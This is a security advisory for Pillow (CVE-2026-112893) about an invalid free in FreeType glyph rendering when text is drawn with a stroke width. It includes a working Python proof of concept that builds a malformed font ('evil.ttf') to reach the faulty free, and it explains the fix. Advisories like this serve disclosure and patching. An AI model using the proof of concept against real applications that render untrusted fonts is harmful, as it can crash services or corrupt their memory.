---
id: "ghsa-j4m9-6w36-pw47"
title: "GHSA-j4m9-6w36-pw47: Pillow: Invalid free in FreeType glyph rendering when a stroker is active"
aliases:
  - "GHSA-j4m9-6w36-pw47"
  - "CVE-2026-112893"
order: 79738978
ghsa:
  id: "GHSA-j4m9-6w36-pw47"
  severity: "HIGH"
  published: "2026-10-21T20:06:34Z"
  modified: "2026-10-21T20:06:34Z"
  ecosystems:
    - "PyPI"
  packages:
    - "pillow"
  cwes:
    - "CWE-457"
    - "CWE-763"
---

# GHSA-j4m9-6w36-pw47: Pillow: Invalid free in FreeType glyph rendering when a stroker is active

| Field | Value |
| --- | --- |
| Advisory | GHSA-j4m9-6w36-pw47 |
| Aliases | CVE-2026-112893 |
| GitHub severity | HIGH |
| CVSS_V4 | `CVSS:4.0/AV:N/AC:L/AT:P/PR:N/UI:N/VC:N/VI:N/VA:H/SC:N/SI:N/SA:N` |
| Weaknesses | [CWE-457](https://cwe.mitre.org/data/definitions/457.html), [CWE-763](https://cwe.mitre.org/data/definitions/763.html) |
| Published | 2026-10-21T20:06:34Z |
| Modified | 2026-10-21T20:06:34Z |
| Reviewed by GitHub | 2026-10-21T20:06:34Z |
| Published by NVD | 2026-10-19T22:17:09Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| PyPI | pillow | introduced 10.0.0, fixed 13.0.0 |  |

## Details

##### Summary
When text is drawn with a non-zero stroke width, Pillow creates a FreeType stroker and then loads each glyph. If `FT_Load_Glyph` fails for a glyph, the cleanup path calls `FT_Done_Glyph` on the `glyph` variable. That variable is not initialized before the first measurement loop, and in the render loop it is not reset to NULL after each glyph is freed. A malformed font loaded from untrusted bytes can force the load error and reach this free. This is a latent memory-safety defect; whether it crashes depends on the value in the uninitialized or stale pointer.

##### Details
`glyph` is declared without a NULL initializer:

- `src/_imagingft.c:848`

The first measurement loop can jump to `glyph_error` before `glyph` is ever assigned:

- `src/_imagingft.c:1010-1013`

In the render loop the glyph is freed at the end of each iteration and not set back to NULL:

- `src/_imagingft.c:1242`

The cleanup frees it whenever a stroker exists:

- `src/_imagingft.c:1253-1256`

`ImageFont.truetype` accepts a file object or bytes, so the font is attacker-suppliable.

##### PoC
This needs `fontTools` and any base TTF (the example uses one bundled with Pillow's tests). It rewrites glyph "A" to claim 5000 contours in a glyph body far too short for them, so `FT_Load_Glyph` returns an error while the face still opens.

```python
import struct
from fontTools.ttLib import TTFont
from PIL import Image, ImageFont, ImageDraw

SRC = "Tests/fonts/FreeMono.ttf"          # any TTF works as a base
tt = TTFont(SRC)
gid = tt.getGlyphID(tt.getBestCmap()[ord("A")])
loca_long = tt["head"].indexToLocFormat
tt.close()

raw = bytearray(open(SRC, "rb").read())
nt = struct.unpack(">H", raw[4:6])[0]
tbl = {}
for i in range(nt):
    rec = 12 + i * 16
    tag = bytes(raw[rec:rec+4]).decode("latin-1")
    off, length = struct.unpack(">II", raw[rec+8:rec+16])
    tbl[tag] = (off, length)
glyf_off = tbl["glyf"][0]; loca_off = tbl["loca"][0]
if loca_long:
    o0 = struct.unpack_from(">I", raw, loca_off + 4*gid)[0]
else:
    o0 = struct.unpack_from(">H", raw, loca_off + 2*gid)[0] * 2
struct.pack_into(">h", raw, glyf_off + o0, 5000)   # numberOfContours = 5000
open("evil.ttf", "wb").write(raw)

f = ImageFont.truetype("evil.ttf", 20)             # face opens
d = ImageDraw.Draw(Image.new("RGB", (64, 64)))
d.text((0, 0), "A", font=f, stroke_width=2)        # load error -> FT_Done_Glyph on bad pointer
```

Result on the pinned build: `FT_Load_Glyph` returns an error and execution reaches the `glyph_error` cleanup that calls `FT_Done_Glyph(glyph)` (the plugin surfaces `OSError: invalid outline`).

##### Impact
Applications that draw text with `stroke_width != 0` using fonts loaded from untrusted bytes can hit an invalid or double free. The correct fix is small: initialize `glyph = NULL` and set it back to NULL after each `FT_Done_Glyph`.

## References

- WEB: <https://github.com/python-pillow/Pillow/security/advisories/GHSA-j4m9-6w36-pw47>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-112893>
- WEB: <https://github.com/python-pillow/Pillow/commit/a7416de7f3a43128179d2cf68df3240ea8dafe13>
- PACKAGE: <https://github.com/python-pillow/Pillow>
- WEB: <https://github.com/python-pillow/Pillow/releases/tag/13.0.0>
